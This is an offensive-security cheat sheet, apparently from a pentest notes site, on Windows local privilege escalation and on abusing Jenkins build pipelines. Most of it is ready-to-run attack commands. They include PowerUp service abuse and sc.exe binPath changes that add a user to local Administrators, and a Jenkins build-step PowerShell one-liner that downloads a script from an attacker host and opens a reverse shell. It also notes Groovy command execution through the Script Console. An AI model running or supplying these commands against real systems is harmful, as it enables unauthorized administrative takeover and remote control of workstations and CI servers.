# Local PrivEsc, SCM & Jenkins

Escalate from a standard local user to `SYSTEM` / Local Administrator on a workstation or member server, or abuse misconfigured CI/CD build pipelines like Jenkins.

---

## 1. Windows Local Privilege Escalation

### Common Vectors
- **Unquoted Service Paths** (spaces in path without quotes, writable parent directory)
- **Weak Service Permissions** (modify `binPath` via `sc.exe` / PowerUp)
- **Modifiable Service Binaries / DLL Hijacking**
- **Token Privileges (`SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`)** → PrintSpoofer / GodPotato
- **AlwaysInstallElevated** registry keys (`HKCU`/`HKLM`)

{% tabs %}
{% tab title="Windows (PowerUp / WinPEAS)" %}
```powershell
# PowerUp automated audit
. C:\AD\Tools\PowerUp.ps1
Invoke-AllChecks

# Abuse modifiable service to add user to local Administrators
Invoke-ServiceAbuse -Name '<VULNERABLE_SERVICE>' -Username '<DOMAIN>\<USER>' -Verbose
```
```cmd
# WinPEAS comprehensive audit
.\winPEASx64.exe

# Check current token privileges
whoami /priv
```
{% endtab %}
{% tab title="Manual Service Abuse" %}
```cmd
sc.exe qc <VULNERABLE_SERVICE>
sc.exe config <VULNERABLE_SERVICE> binPath= "cmd /c net localgroup administrators <USER> /add"
sc.exe stop <VULNERABLE_SERVICE>
sc.exe start <VULNERABLE_SERVICE>
```
{% endtab %}
{% endtabs %}

---

## 2. Jenkins CI/CD Pipeline Exploitation

Jenkins servers in AD labs and enterprise networks often run under privileged service accounts or domain admin contexts.

### 1. Check Application Whitelisting (AppLocker / SRP)
```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\SRPV2
```

### 2. Execute Build Step Payload
1. Open **Jenkins Dashboard → Project → Configure → Build**.
2. Add build step: **Execute Windows batch command**.
3. Run an in-memory PowerShell payload (or copy/execute a loader):

```powershell
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress <ATTACKER_IP> -Port 4444"
```

{% hint style="tip" %}
Also check Jenkins **Manage Jenkins → Script Console** (`/script`) for Groovy command execution: `"whoami".execute().text`.
{% endhint %}

